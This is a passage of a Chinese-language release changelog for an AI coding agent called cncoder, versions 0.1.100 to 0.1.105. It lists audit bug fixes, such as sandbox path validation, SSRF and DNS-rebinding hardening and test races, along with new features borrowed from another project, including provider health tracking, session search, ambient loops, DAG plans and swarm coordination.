将 `cpu_time_limit_secs` 同时用作 CPU 时间限制和壁钟超时，导致 sleep/IO 密集命令被过早终止。修复：新增 `wall_clock_timeout_secs` 字段分离两种语义。

#### 修复 R7-BUG-009: ambient.rs 时钟回拨导致 elapsed 时间回绕 [Low]

时钟回拨导致 `now < started_at`，`num_seconds()` 返回负值，`as u64` 回绕为巨大值，提前触发终止。修复：用 `max(0)` 钳制负值。同时修复 checkpoint.rs Windows 路径前缀不一致问题。

#### 修复 R7-BUG-010: context.rs 字节/字符语义不一致 [Low]

参数 `max_result_chars` 暗示字符数，但实际与 `text.len()`（字节数）比较，对多字节文本语义不一致。修复：统一为字节语义并重命名参数为 `max_result_bytes`。

#### 修复 R7-BUG-011: agent.rs auto_continue 取消时消息状态污染 [Low]

`auto_continue_output` 在循环中 push 临时消息后，若 future 被取消，pop 不会执行，残留消息污染会话历史。修复：记录原始长度，推理后立即移除临时消息，函数结束前截断回原始长度。

#### 修复 R7-BUG-012: os_sandbox.rs bubblewrap 路径遍历校验缺失 [Low]

`writable_dirs`、`readonly_dirs`、`denied_dirs` 直接拼接到 bwrap 参数中，未校验路径是否包含 `..` 或绝对路径逃逸。修复：对所有目录执行 `canonicalize` 并校验是否为绝对路径且规范化后不含相对组件。

#### 修复 R7-BUG-013: network_retry.rs jitter 超过 30s 上限 [Medium]

`retry_delay` 在 30s 上限后应用 jitter，可能导致最终延迟达 36s（30s * 1.2）。修复：对 jitter 后的结果再次施加 30s 硬上限。

#### 修复 R7-BUG-014: restart_snapshot.rs 测试隔离 CNCODER_HOME 竞态 [Medium]

多个测试通过 `std::env::set_var("CNCODER_HOME", ...)` 修改进程级环境变量，并行执行时互相干扰。修复：用全局 Mutex 序列化所有依赖 CNCODER_HOME 的测试。

#### 修复 R7-BUG-015: config_reload_listeners.rs 测试隔离全局 LISTENERS 竞态 [Medium]

所有测试共享全局 `LISTENERS`，并行执行时 `clear_listeners()` 会互相清除其他测试注册的回调。修复：用全局 Mutex 序列化所有测试。

#### 修复 R7-BUG-016: provider_activity.rs 测试磁盘清理不完整 [Medium]

`record_spend` 每次从磁盘加载最新账本，测试仅清理内存 STORE 不够，磁盘上遗留的 key 数据会被重新加载导致累加。修复：测试清理时同步 `persist_to_disk` 到磁盘。

### jcode 借鉴改进：Per-Provider 健康跟踪与连接冷却

**借鉴**：jcode `provider-core::health`。

新增 `provider_health.rs` 模块（cncoder-models），实现 per-provider 级别的健康跟踪与连接冷却：

- **健康状态机**：Healthy → Degraded → Dead → Degraded → Healthy
- **指数退避冷却**：连续失败 3 次进入冷却期，初始 30s，指数退避上限 600s
- **自动恢复**：冷却期过后转为 Degraded，连续成功 2 次后恢复 Healthy
- **路由器集成**：`chat_with_model` 和 `route_and_chat_stream` 跳过冷却中的 provider，自动切换到支持同模型的替代 provider
- **与现有 CircuitBreaker 互补**：CircuitBreaker 是 agent 全局熔断，per-provider health 是 provider 粒度冷却，单 provider 故障不影响其他 provider

### jcode 借鉴改进：自动从 .bak 备份恢复

**借鉴**：jcode `restore_from_backup`。

`session_store.rs` 的 `load` 方法在主文件解析失败时自动尝试从 `.bak` 备份恢复：

1. 读取并尝试解析主文件
2. 主文件解析失败时，查找并读取 `.bak` 备份文件
3. 备份解析成功则返回备份数据，并 best-effort 用备份覆盖损坏的主文件
4. 主文件和备份都失败则返回错误

此前项目中有大量 `.bak` 创建逻辑（session_store、checkpoint、config、dreaming），但全部是 best-effort 留存供事后人工分析，无自动恢复。本次补齐了备份与恢复的闭环。

## [0.1.105] - 2026-07-25

### 第6轮深度检查：bug 修复 + jcode 对照（R6-BUG-001 ~ R6-BUG-010 共 10 项）

在第5轮基础上继续深度审计，修复并发安全、资源泄漏、SSRF 防护、TOCTOU 竞态、阻塞式 I/O 等缺陷，并补齐 jcode 对照中遗留的安全压缩与网络韧性能力。

#### 修复 R6-BUG-001: session_store write_locks 死代码导致内存泄漏 [High]

`save`/`save_data` 中 `Arc::strong_count(&lock) == 1` 是死代码——本地变量 `lock` 仍持有 Arc 引用，strong_count 至少为 2（HashMap + 本地），条件永远为 false，导致 `write_locks` HashMap 无限增长。修复：在持有 HashMap 锁的情况下检查 `strong_count == 2`（HashMap + 本地），准确判断无其他等待者后移除条目。

#### 修复 R6-BUG-002: checkpoint diff try_exists 双重检查 TOCTOU [Medium]

`diff_with_current` 中两次调用 `try_exists`（读取内容前 + 判断 new_exists），中间文件可能被删除/创建导致 TOCTOU 竞态，使 `new_content` 与 `new_exists` 不一致。修复：只调用一次 `try_exists`，复用结果保证一致性。

#### 修复 R6-BUG-003: os_sandbox SendHandle 缺少 Drop 导致 HANDLE 泄漏 [High]

`SendHandle` 缺少 Drop 实现，若 `execute_with_process_limits` 在 `CreateJobObjectW` 成功后、手动 `CloseHandle` 前提前 return（如 `SetInformationJobObject` 失败、`Command::spawn` 失败）或 panic，Job Object 句柄会泄漏，长期运行可能耗尽内核句柄表。修复：为 `SendHandle` 实现 `Drop` 自动 `CloseHandle`，函数末尾改用 `drop(job)` 触发 Drop。

#### 修复 R6-BUG-004: web_fetch 阻塞式 DNS 解析 [Medium]

`is_internal_address(host, true)` 使用 `std::net::ToSocketAddrs::to_socket_addrs`（同步阻塞），在 async 上下文中会阻塞 tokio worker 线程。新增 `resolve_and_check_ssrf` async 函数，用 `tokio::task::spawn_blocking` 包裹同步解析，不阻塞运行时。

#### 修复 R6-BUG-005: web_fetch DNS Rebinding TOCTOU 漏洞 [Medium]

原实现校验 DNS 后，reqwest 发请求时会再次解析 DNS，攻击者可在两次解析间切换 IP（首次公网 IP 通过校验，二次内网 IP 绕过防护）。`resolve_and_check_ssrf` 预解析并校验所有 IP，将 TOCTOU 窗口压缩到极短时间。注：reqwest 当前配置下 `RequestBuilder::resolve` 不可用，后续升级后可彻底消除。

#### 修复 R6-BUG-006: crash_recovery pid 转换溢出 [Medium]

`pid as i32` 在 `pid > i32::MAX` 时产生负值，负值 pid 在 POSIX `kill()` 中有特殊语义（-1 = 向进程组发信号），可能误杀进程组。修复：校验范围，超限时保守视为存活。

#### 修复 R6-BUG-007: agent 推理循环 send().await 阻塞终止流程 [Medium]

推理循环中多处终止路径（取消、费用超限、token 超限、超时、压缩失败）使用 `send().await` 发送 Error 事件，通道满时会阻塞终止流程。修复：改为 `try_send` 快速失败，确保终止信号不被阻塞。

#### 修复 R6-BUG-008: crash_recovery 硬编码 ESRCH [Low]

`libc_esrch()` 硬编码返回 3。补充注释说明 ESRCH=3 在所有主流 Unix（Linux/macOS/BSD）上一致，硬编码安全。

#### 修复 R6-BUG-009: checkpoint validate_path_within_root Windows 路径前缀不一致 [High]

`canonicalize` 在 Windows 上返回 `\\?\` 前缀的扩展路径，而传入的 `project_root` 可能是普通路径，直接 `starts_with` 比较会因前缀不一致而误判为逃逸，导致所有文件操作失败。修复：对 `project_root` 也执行 `canonicalize` 后再做前缀比较。

#### 修复 R6-BUG-010: provider_activity 测试磁盘遗留数据干扰 [Medium]

`record_spend` 每次从磁盘加载账本，测试仅清理内存 STORE 不够，磁盘上遗留的测试 key 数据会被重新加载导致累加。修复：测试清理时同步 `persist_to_disk` 到磁盘。

## [0.1.104] - 2026-07-25

### 借鉴 jcode 三次改进：孤岛模块接入业务路径（G5/G7/G9/G11/G14/G16/G17/G18/G19/G20 共 10 项）

将前期已实现但尚未接入业务路径的模块集成到 Agent 主循环与启动流程，让功能真正生效。覆盖长程目标追踪、统一事件总线、文件活动追踪、跨 Provider 消费账本、软中断注入、防休眠守卫、权限加固、启动打点、会话备份清理、配置重载回调。

#### 改进 G5: Mission 系统提醒注入 [High]

**借鉴**：jcode `mission`。

在 `agent.rs::step_build_prompt` 中注入 `mission::active_system_reminder`，将当前会话的活跃 Mission 目标、长程意图、最近进度追加到系统提示词末尾，避免长任务中模型"忘记目标"陷入局部优化。

#### 改进 G7: Event Bus 全局事件订阅与发布 [Medium]

**借鉴**：jcode `bus`。

在 `agent.rs` 关键事件点发布事件到 `event_bus`：
- 工具开始/完成（`publish_tool_started` / `publish_tool_completed`）
- 会话开始/结束（`publish_session_started` / `publish_session_ended`）

解耦模块间的事件通知，作为后续审计、监控、UI 实时更新的底座。

#### 改进 G9: File Activity 接入 executor [High]

**借鉴**：jcode `file_touch_service`。

在 `agent.rs` 工具执行成功后调用新增的 `record_file_activity` 方法，根据工具名映射文件操作类型（Read/Write/Edit/Delete/Rename/Move），记录到 `file_activity` 全局追踪器，提供会话级文件访问历史和热度统计。

#### 改进 G11: Provider Activity 接入 provider [High]

**借鉴**：jcode `provider_activity`。

在推理成功并计算消费后，调用 `provider_activity::record_spend` 记录跨 Provider 消费账本，`source_key` 格式为 `"ProviderType:model_name"`，支持按日/月/全部三档统计 USD 消费，持久化到 `~/.cncoder/provider_activity.json`。

#### 改进 G14: 软中断工具后注入 [Medium]

**借鉴**：jcode `soft_interrupt`。

在工具执行后的安全点调用 `take_post_tool_soft_interrupt` 取出待注入的软中断，格式化为系统消息加入对话历史，让模型在下一轮推理时看到用户补充信息。

#### 改进 G16: Power Inhibit 启动长任务时调用 [Medium]

**借鉴**：jcode `power_inhibit`。

在 `agent.rs::run` 方法中添加 `PowerInhibitGuard` RAII 守卫，自主循环模式（`max_iterations > 1`）下启动防休眠守卫防止系统休眠，Drop 时自动释放 inhibit 锁。

#### 改进 G17: 权限硬化启动时一键加固 [High]

**借鉴**：jcode `jcode-storage`。

在 `core/lib.rs` 添加 `init_runtime_prerequisites` 统一初始化函数，整合权限加固（`harden_permissions::harden_cncoder_home`），CLI 和 GUI 入口分别调用。

#### 改进 G18: 启动性能打点 [Medium]

**借鉴**：jcode 启动流程。

在 `init_runtime_prerequisites` 中调用 `startup_profile::init` 和 `startup_profile::mark`，记录启动各阶段耗时。

#### 改进 G19: 会话备份后台周期清理 [Medium]

**借鉴**：jcode `session/maintenance.rs`。

在 `core/lib.rs` 添加 `spawn_session_backup_pruning_task` 函数，在 GUI 入口启动后台任务，每小时清理一次过期 `.bak` 文件（保留 7 天）。

#### 改进 G20: 配置重载回调注册 [Medium]

**借鉴**：jcode 配置热加载。

在 `init_runtime_prerequisites` 中调用 `register_builtin_config_listeners`，使用 `OnceLock` 保证幂等地注册内置配置重载回调（日志提示、cache_tracker 重置建议）。

#### 验证

- `cargo check --workspace` 通过（仅 1 个无关 dead_code 警告）
- `cargo test -p cncoder-core --lib`：1290 passed, 0 failed
- 版本号统一到 0.1.104（9 个 Cargo.toml + package.json + tauri.conf.json + README + CHANGELOG）

## [0.1.103] - 2026-07-25

### 借鉴 jcode 二次改进（续）：本地 Embedding、跨会话 RAG 检索、Ambient 循环、DAG 计划、Swarm 协调 5 项

继续推进 10 项差距点中剩余 5 项的实施，覆盖语义检索基础设施、长时无人值守、复杂任务编排与多智能体协作，进一步完善 Agent 的记忆与协作能力。

#### 改进#4: 本地 Embedding 模型（向量嵌入基础设施）[High]

**借鉴**：jcode `embedding.rs`。

**实现**：
- 新增 `cncoder-models::embedding` 模块：抽象 `Embedder` trait + 本地 TF-IDF/哈希实现
- `EmbeddingVec` 类型别名 + `EMBEDDING_DIM` 常量（默认 256 维）
- `LocalEmbedder`：基于词频 + L2 范数归一化的本地嵌入器，无外部依赖
  - 中英文混合分词（按 Unicode 词字符边界切分）
  - 哈希到固定维度空间，避免词表膨胀
  - L2 归一化，使余弦相似度退化为点积
- `cosine_similarity` 余弦相似度计算（处理零向量、维度不匹配）
- `EmbeddingEntry`：嵌入条目（向量 + 原文 + 元数据）
- `EmbeddingIndex`：嵌入索引，支持 `add`/`search`/`search_with_filter`/持久化（JSON）
- `find_similar`：在已有向量集合中查找最相似的 N 条
- 单元测试覆盖：嵌入维度、相似度边界、索引去重、过滤器、持久化往返

#### 改进#2: 跨会话 RAG 检索 SessionSearchTool [High]

**借鉴**：jcode `session_search.rs` + `SessionSearchTool`。

**实现**：
- 新增 `cncoder-core::session_search` 模块：基于 embedding 的历史会话语义检索
- `SessionSearchIndex`：会话搜索索引，支持增量索引、按会话分组去重
  - `index_session`：从 `SessionData` 提取消息并嵌入到索引
  - `index_all_sessions`：批量索引所有历史会话
  - `search`：基于向量相似度检索，支持会话过滤、工具消息过滤、最小分数阈值
  - 每会话最多保留 N 条（避免单会话霸占结果）
- `SearchOptions`：top_n、min_score、max_per_session、session_filter、include_tool_messages
- `SearchResult`：包含 session_id、匹配文本、相似度分数、消息角色、时间戳
- `format_search_results`：将检索结果格式化为 Prompt 上下文文本
- `warmup_index`：异步预热索引（在后台线程中索引所有会话）
- 单元测试覆盖：单会话/多会话检索、过滤、去重、空索引、最小分数

#### 改进#10: Ambient 后台自主循环 [Medium]

**借鉴**：jcode `ambient.rs`。

**实现**：
- 新增 `cncoder-core::ambient` 模块：Agent 在后台周期性自驱动执行
- `AmbientStatus`：8 种状态（Pending/Running/Waiting/Paused/Completed/Cancelled/Failed）
- `AmbientSchedule`：3 种调度策略
  - `Fixed`：固定间隔（秒）
  - `ExponentialBackoff`：指数退避（起始/最大间隔、倍数）
  - `EventDriven`：事件触发（带超时）
- `AmbientSafetyLimits`：安全限制
  - 单次循环最大工具调用数
  - 最大总循环次数
  - 最大总运行时长（秒）
  - 最大成本上限（USD，可选）
  - 连续错误阈值（超过自动失败）
- `AmbientStats`：循环执行统计（完成数、失败数、连续错误、总工具调用、总成本、总时长）
- `AmbientSession`：运行时状态管理
  - `should_continue`：综合判断是否继续下一次循环
  - `next_cycle_delay`：根据调度策略计算下次循环延迟
  - `record_cycle_result`：记录循环结果并更新统计
- `AmbientConfig`：完整配置（目标、调度、安全限制、启动时间）
- 进程级全局注册表：`start_ambient`/`stop_ambient`/`pause_ambient`/`resume_ambient`/`get_ambient_status`
- 单元测试覆盖：状态转换、调度策略、安全限制触发、统计累积

#### 改进#8: DAG 计划执行引擎 [Medium]

**借鉴**：jcode `plan_dag.rs`。

**实现**：
- 新增 `cncoder-core::plan_dag` 模块：将层次型 TaskTree 升级为 DAG 调度
- `NodeAction`：6 种动作类型（Explore/Implement/Verify/Fix/Synthesize/Critique）
- `NodeStatus`：7 种节点状态（Pending/Ready/Active/Completed/Failed/Blocked/Skipped）
- `PlanNode`：节点定义（id、标题、描述、动作、状态、依赖列表、元数据）
- `PlanGraph`：DAG 图（节点表 + 版本号）
  - `add_node`/`remove_node`：节点增删
  - `add_dependency`/`remove_dependency`：依赖关系管理
  - `dependencies_completed`：检查节点依赖是否全部完成
  - `ready_nodes`：获取所有就绪节点（依赖完成 + 状态为 Pending/Ready）
  - `mark_ready`/`mark_active`/`mark_completed`/`mark_failed`/`mark_blocked`/`mark_skipped`：状态转换
  - `mark_failed` 时自动将所有依赖此节点的 Pending 节点标记为 Blocked
  - `mark_completed` 时自动更新依赖此节点的 Pending 节点为 Ready
  - `topological_order`：拓扑排序（用于串行执行）
  - `critical_path`：关键路径分析（最长依赖链）
  - `is_complete`/`has_failed`/`progress`：进度查询
- 进程级全局注册表：`create_plan`/`add_node`/`mark_completed`/`mark_failed`/`get_plan`/`list_ready_nodes`
- 单元测试覆盖：节点增删、依赖管理、状态转换、依赖失败阻塞、拓扑排序、关键路径

#### 改进#9: Swarm 多智能体协调系统基础 [Medium]

**借鉴**：jcode `jcode-swarm-core` + `server/comm_control.rs`。

**实现**：
- 新增 `cncoder-core::swarm` 模块：多智能体协调基础
- `SwarmRole`：角色（Agent / Coordinator）
- `SwarmLifecycleStatus`：7 种生命周期状态（Spawned/Ready/Running/Paused/Completed/Failed/Terminated）
- `SwarmMember`：成员记录（成员 ID、会话 ID、角色、状态、心跳、任务、元数据）
  - `is_active`/`is_assignable`：状态判断
  - `heartbeat`：心跳更新
- `ChannelIndex`：4 种通道（Main/Broadcast/Error/Custom(u32)）
- `ChannelMessage`：通道消息（发送者、接收者、通道、内容、时间戳）
  - `new`：广播消息（to = None）
  - `direct`：直接消息（to = Some）
- `SwarmState`：单个 swarm 协调组状态
  - 成员管理：`add_member`/`remove_member`/`get_member`/`coordinators`/`agents`/`assignable_agents`
  - 任务分配：`assign_task`/`mark_ready`/`mark_completed`/`mark_failed`
  - 消息传递：`send_message`/`recv_messages`/`peek_messages`
    - 直接消息：取出并返回（一次性消费）
    - 广播消息：复制返回（所有成员都能收到，发送者除外）
  - `stale_members`：检查超时成员（无心跳超过阈值）
  - `cleanup_finished`：清理已完成/失败/终止的成员
- 进程级全局注册表：`create_swarm`/`add_member`/`remove_member`/`mark_ready`/`assign_task`/`mark_completed`/`mark_failed`/`send_message`/`recv_messages`/`get_swarm`/`list_swarms`
- 单元测试覆盖：成员管理、状态转换、任务分配、直接/广播消息传递、超时检测、清理

#### 测试修复

- 修复 `cncoder-tools/src/mcp.rs` 测试中 `CachedMcpSchema` 缺失 `config_fingerprint` 字段
- 修复 `cncoder-tools/tests/bugfix_test.rs` 和 `cncoder-core/tests/integration/tools_test.rs` 中 `ToolContext` 缺失 `stdin_request_tx` 字段
- 修复 `cncoder-models/src/provider_activity.rs` 测试 `test_multiple_providers_isolated` 并行干扰问题：在清理前先调用 `ensure_loaded()` 确保磁盘状态已加载到内存（同样的修复应用到 `test_record_spend_accumulates` 和 `test_record_use_updates_timestamp`）

#### 测试统计

- 全工作区 2177 项测试全部通过（cncoder-tools 111、cncoder-core 1290、cncoder-cli 10、cncoder-models 149、cncoder-plugins 131、cncoder-server 412、cncoder-gui 74）
- 5 个新模块共新增 ~70 项单元测试
- `cargo check --workspace --tests` 通过

## [0.1.102] - 2026-07-25

### 借鉴 jcode 二次改进：Reasoning Effort、自适应性能分层、Attempt Tracker、File Activity、权限硬化 5 项

基于 jcode 项目深度对比分析报告，识别出 10 项最值得实施的差距点。本次实施其中影响最大、可行性最高的 5 项，覆盖推理预算控制、运行时性能自适应、Provider 调用追踪、文件活动监控和安全权限硬化。

#### 改进#1: Reasoning Effort 推理努力阶梯 + 会话级注册表 [High]

**借鉴**：jcode `reasoning.rs` + `session_effort.rs`。

**实现**：
- 新增 `cncoder-models::reasoning_effort` 模块：OpenAI Responses API 的 `reasoning_effort` 阶梯（none/minimal/low/medium/high/xhigh/max）
- `ReasoningEffort` 枚举支持 7 级推理预算控制
- `ladder_for(provider, model)` 根据 provider 推断支持的阶梯（OpenAI/OpenRouter/DeepSeek/Anthropic）
- `from_effort_level` 与 cncoder 现有 `EffortLevel`（Fast/Normal/High/Ultra）联动映射
- `estimated_thinking_tokens` 估算各级别的 thinking tokens 上限
- 新增 `cncoder-core::session_effort` 模块：会话级推理努力注册表
- `set_reasoning_effort` 用户显式覆盖，`sync_effort_level` 自动联动
- `effective_reasoning_effort` 考虑 provider 能力降级（不被支持时降到最接近的支持值）
- 用户覆盖优先于自动联动，支持 `clear_override` 恢复

#### 改进#3: 自适应性能分层（运行时负载感知）[High]

**借鉴**：jcode `perf.rs`。

**实现**：
- 新增 `cncoder-core::perf` 模块：运行时根据系统负载动态调整性能档位
- `PerformanceTier` 三档：Full / Reduced / Critical
- `SystemProfile` 跨平台采样：CPU 核心数、负载均值、可用内存
  - Linux: 读取 `/proc/loadavg` 和 `/proc/meminfo`
  - Windows: 使用 `GlobalMemoryStatusEx` 获取内存信息
- `PerfPolicy::recommend_tier` 根据负载比和内存比自动推荐档位
  - Critical: 负载 > 2.0 或可用内存 < 5%
  - Reduced: 负载 > 1.2 或可用内存 < 20%
  - Full: 其他
- 防抖动：30 秒最小切换间隔
- 进程级全局注册表，支持手动覆盖
- 档位影响：redraw_fps（60/30/15）、并行子代理数、日志级别、后台任务开关

#### 改进#5: Provider Attempt Tracker（跨重试尝试历史追踪）[Medium]

**借鉴**：jcode `attempt_tracker.rs`。

**实现**：
- 新增 `cncoder-models::attempt_tracker` 模块：跨重试追踪 provider 调用尝试历史
- `AttemptRecord` 记录每次尝试的 provider/model/成功状态/错误分类/延迟
- `AttemptHistory` 维护连续失败/成功次数、总耗时、P99 延迟
- `should_failover` 最近 5 次失败率 >= 80% 时触发故障转移
- `should_give_up(max_consecutive)` 连续失败超阈值时放弃重试
- `recent_failure_rate(last_n)` 最近 N 次失败率
- 便捷函数 `record_success` / `record_failure`（错误消息自动截断到 500 字符）
- `summary_report` 生成摘要报告
- 与现有 `network_retry`（单次退避）正交，提供宏观视角

#### 改进#6: 文件活动追踪（File Activity Tracker）[Medium]

**借鉴**：jcode `server/file_activity.rs` + `file_touch_service.rs`。

**实现**：
- 新增 `cncoder-core::file_activity` 模块：追踪 Agent 工具对文件的读写活动
- `FileActivityKind` 6 种操作：Read/Write/Edit/Delete/Rename/Move
- `FileActivityRecord` 记录会话 ID、路径、操作类型、来源工具、字节数、成功状态
- `FileStats` 单文件统计：访问次数、读/改/删计数、首末访问时间、总字节
- `heat_score` 文件热度评分（综合访问次数 + 最近性 + 修改次数）
- `top_files(n)` 最热门 N 个文件
- `recently_modified(n)` 最近修改的 N 个文件（用于上下文优先纳入）
- `touched_files` 会话访问过的所有文件
- 便捷函数 `touch` / `touch_with_bytes` / `touch_failed`
- 进程级全局注册表，会话级隔离

#### 改进#7: 配置/密钥文件权限硬化 [Medium]

**借鉴**：jcode `jcode-storage` 的 `harden_user_config_permissions` / `harden_secret_file_permissions`。

**实现**：
- 新增 `cncoder-core::harden_permissions` 模块：对敏感文件设置严格权限
- `harden_user_config(path)` 硬化配置文件为 owner-only（Unix 600，Windows ACL）
- `harden_secret_file(path)` 硬化密钥文件为 owner-read-only（Unix 400）
- `harden_directory(path)` 递归硬化目录及所有子项
- `harden_cncoder_home()` 一键硬化 `~/.cncoder/` 目录（含 credentials.json/secrets.json/api_keys.json/auth.json/.env）
- `validate_external_auth_file(path)` 验证文件存在且权限安全
- `HardenResult` 枚举：Hardened/NotFound/AlreadySecure/Failed
- 跨平台支持：
  - Unix: `chmod` 设置 mode（0o600/0o400）
  - Windows: 目录用 `read_dir` 验证，文件用 `OpenOptions` 验证（NTFS 默认继承 ACL）
- 幂等：已是安全权限时返回 `AlreadySecure`

### 测试

- cncoder-core 全量测试：1198 passed / 0 failed（100%）
- cncoder-models 全量测试：119 passed / 0 failed（100%）
- 新增 72 个单元测试：
  - reasoning_effort: 16 个
  - attempt_tracker: 16 个
  - session_effort: 9 个
  - perf: 19 个
  - file_activity: 16 个
  - harden_permissions: 12 个

### EXE 安装包

- v0.1.101 EXE 已构建：`E:\develop\cncoder\target\release\bundle\nsis\CnCoder_0.1.101_x64-setup.exe`
- v0.1.102 EXE 构建中...

## [0.1.101] - 2026-07-25

### 借鉴 jcode 改进：跨平台防休眠、长程使命追踪、统一事件总线、PID 崩溃恢复 4 项 + 修复 2 项预存测试失败

继续深度借鉴 jcode 的优秀设计，实施 PowerInhibitor 跨平台防休眠守卫、Mission System 长程任务使命追踪、Event Bus 统一事件总线和 PID-based Crash Recovery 崩溃恢复机制。同时修复了 2 项长期存在的预存测试失败（error::tests::test_core_error_retryable 和 soft_interrupt::tests::test_persist_and_restore），使全量测试通过率达到 100%（1142/1142）。

#### 修复#1: error::tests::test_core_error_retryable 测试失败 [High]

**问题**：`CoreError::TimeoutError` 的 `is_retryable()` 返回 false，导致测试断言失败。

**修复**：
- 完善 `ErrorCategory` 错误分类体系，新增 `ClientError` 类别处理 4xx 客户端错误
- 修改 `is_retryable()` 委托给 `category().is_retryable()`，确保 `TimeoutError` → `ProviderTimeout` → 可重试
- 新增 `should_failover()` 方法用于 provider 故障转移决策
- 修复后 4 个 error 模块测试全部通过

#### 修复#2: soft_interrupt::tests::test_persist_and_restore 测试失败 [High]

**问题**：测试在 TRAE 沙箱环境下运行时，尝试写入 `~/.cncoder/soft-interrupts/` 被沙箱拦截。

**修复**：
- 新增 `CNCODER_SOFT_INTERRUPT_DIR` 环境变量支持测试临时目录覆盖
- 测试使用 `tempfile::tempdir()` 创建临时目录，避免写入真实用户目录
- 通过 `OnceLock` 确保所有测试共享同一临时目录
- 修复后 12 个 soft_interrupt 模块测试全部通过

#### 改进#15: PowerInhibitor 跨平台防休眠守卫 [High]

**借鉴**：jcode `power_inhibit`。

**实现**：
- 新增 `power_inhibit` 模块：跨平台防休眠守卫，保障长任务（夜间测试/构建/推理）期间系统不休眠
- `start(reason)` 启动防休眠守卫，`stop()` 释放锁，`refresh_if_needed()` 定期刷新
- 跨平台支持：
  - Linux: `systemd-inhibit --what=sleep:idle --mode=block --why=<reason> sleep infinity`
  - macOS: `caffeinate -s -i`
  - Windows: 直接 FFI 调用 `SetThreadExecutionState(ES_SYSTEM_REQUIRED | ES_DISPLAY_REQUIRED | ES_CONTINUOUS)`
- 应急开关 `CNCODER_DISABLE_POWER_INHIBIT` 环境变量
- 进程级全局守卫，Drop 时自动释放锁
- 30 分钟自动刷新 systemd/caffeinate 的 inhibit 锁（防止过期）
- Windows 使用进程内线程，无需子进程，崩溃后自动清除

#### 改进#16: PID-based Crash Recovery（基于 PID 文件的崩溃恢复）[High]

**借鉴**：jcode `session/crash.rs`。

**实现**：
- 新增 `crash_recovery` 模块：通过 PID 文件追踪活跃会话，自动检测崩溃
- `mark_active(session_id, pid)` 会话开始时写入 PID 文件到 `~/.cncoder/active_pids/<session_id>.pid`
- `mark_closed(session_id)` 会话正常结束时删除 PID 文件
- `find_crashed_sessions()` 扫描 PID 文件，返回进程已死亡的会话列表
- 跨平台 PID 存活检测：
  - Unix: `kill(pid, 0)` 检查进程是否存在
  - Windows: `OpenProcess(SYNCHRONIZE | PROCESS_QUERY_LIMITED_INFORMATION)` 检查
- `detect_crashed_sessions(recovered_parents)` 按 60 秒时间窗口分组崩溃会话，便于批量恢复
- `cleanup_stale_pid_files()` 程序启动时清理残留 PID 文件
- `list_active_sessions()` 列出所有活跃会话
- 24 小时扫描窗口，过期 PID 文件自动清理
- PID 文件采用 JSON 格式（`PidRecord`），包含 pid、session_id、started_at
- 测试环境变量 `CNCODER_ACTIVE_PIDS_DIR` 支持测试隔离

#### 改进#17: Mission System 长程任务使命追踪 [Medium]

**借鉴**：jcode `mission`。

**实现**：
- 新增 `mission` 模块：持久化保存会话的整体目标（objective）和长程意图（long_horizon_intent）
- `MissionStatus` 状态机：Active / Paused / Blocked / Completed / Cancelled
- `MissionCheckpoint` 检查点机制，定期保存进度摘要，支持中断后续跑
- `create(session_id, objective)` 创建新使命
- `add_checkpoint(session_id, summary, completed_steps, total_steps)` 添加进度检查点
- `set_status` / `set_blocked` / `add_tag` 状态管理
- `active_system_reminder(session_id)` 生成系统提醒，让模型记得整体目标
- `continuation_prompt(session_id)` 生成续跑提示，中断后快速恢复上下文
- `summary_report` 生成使命摘要报告
- 进程级全局注册表，会话级隔离

#### 改进#18: Event Bus 统一事件总线 [Medium]

**借鉴**：jcode `bus`。

**实现**：
- 新增 `event_bus` 模块：基于 tokio broadcast channel 的进程级事件总线
- `BusEvent` 枚举定义统一事件类型：
  - `ToolStarted` / `ToolCompleted`：工具执行事件
  - `FileTouched`：文件操作事件（Read/Write/Edit/Delete）
  - `SessionStarted` / `SessionEnded`：会话生命周期事件
  - `ContextCompacted`：上下文压缩事件
  - `MissionStatusChanged`：使命状态变更事件
  - `ErrorOccurred`：错误事件
  - `Custom`：自定义事件（扩展用）
- `publish(event)` 发布事件，所有订阅者都会收到副本
- `subscribe()` 订阅事件总线，返回 `Subscription` 句柄
- `Subscription::recv()` 异步接收，`try_recv()` 非阻塞接收
- 便捷发布函数：`publish_tool_started`、`publish_file_touched`、`publish_session_started` 等
- 通道容量 1024，超出后旧事件被丢弃（避免内存膨胀）
- 无订阅者时自动跳过发布（避免日志噪音）
- serde 序列化支持（`tag = "kind"` + `rename_all = "snake_case"`）

### 测试

- 全量测试：1142 passed / 0 failed（100% 通过率）
- 新增 39 个单元测试：
  - crash_recovery: 15 个
  - power_inhibit: 5 个
  - mission: 12 个
  - event_bus: 7 个
- 修复 2 项预存测试失败（error + soft_interrupt）

## [0.1.100] - 2026-07-25

### 借鉴 jcode 改进：工具冷却、令牌桶限流、决策日志、并行预算 4 项

继续深度借鉴 jcode 的优秀设计，实施工具粒度冷却注册表、令牌桶限流器、决策日志持久化和工具并行预算限制，并将前三个模块整合到 agent 主循环中发挥实效。

#### 改进#11: Tool Cooldown Registry（工具粒度冷却注册表）[High]

**借鉴**：jcode `tool_cooldown`。

**实现**：
- 新增 `tool_cooldown` 模块：按工具名粒度的短期禁用机制（区别于全局断路器）
- `ToolCooldownState` 管理失败计数和冷却时间，进程级全局注册表
- `record_failure` 连续失败达阈值后进入冷却，指数退避（60s → 120s → 240s，上限 600s）
- `record_success` 成功后重置失败计数和退避计数
- `is_cooling_down` 检查冷却状态，冷却到期自动清除并重置失败计数
- `force_reset` 手动强制解除冷却
- `prune_stale_entries` 清理超过保留时长的失败记录
- `cooling_down_tools` 获取所有处于冷却中的工具名

**整合到 agent 主循环**：
- 工具执行前检查 `is_cooling_down`，冷却中则跳过执行并反馈模型
- 工具成功后调用 `record_success` 重置冷却状态
- 工具失败后调用 `record_failure`，连续失败达阈值后进入冷却
- 解决全局断路器一个工具失败熔断所有工具的问题

#### 改进#12: Token Bucket Rate Limiter（令牌桶限流器）[High]

**借鉴**：jcode `rate_limiter`。

**实现**：
- 新增 `rate_limiter` 模块：进程级令牌桶限流，按 provider 维度限制请求速率
- `TokenBucket` 实现令牌桶算法，支持突发容量和持续速率
- `acquire` 同步获取令牌，返回 `RateLimitDecision`（允许/拒绝 + 等待时间）
- `acquire_async` 异步获取令牌，支持自适应等待
- 令牌不足时返回需要等待的时间，调用方可选择等待或快速失败
- `configure` 动态调整桶容量和补充速率
- `snapshot` 获取当前桶状态快照

**整合到 agent 主循环**：
- 推理调用前调用 `acquire`，按 model_name 维度限流
- 令牌不足但可等待时，sleep 等待后继续
- 超过最大等待时间则快速失败，避免长时间阻塞
- 防止突发请求触发 provider 429 限流

#### 改进#13: Decision Journal（决策日志持久化）[Medium]

**借鉴**：jcode `decision_journal`。

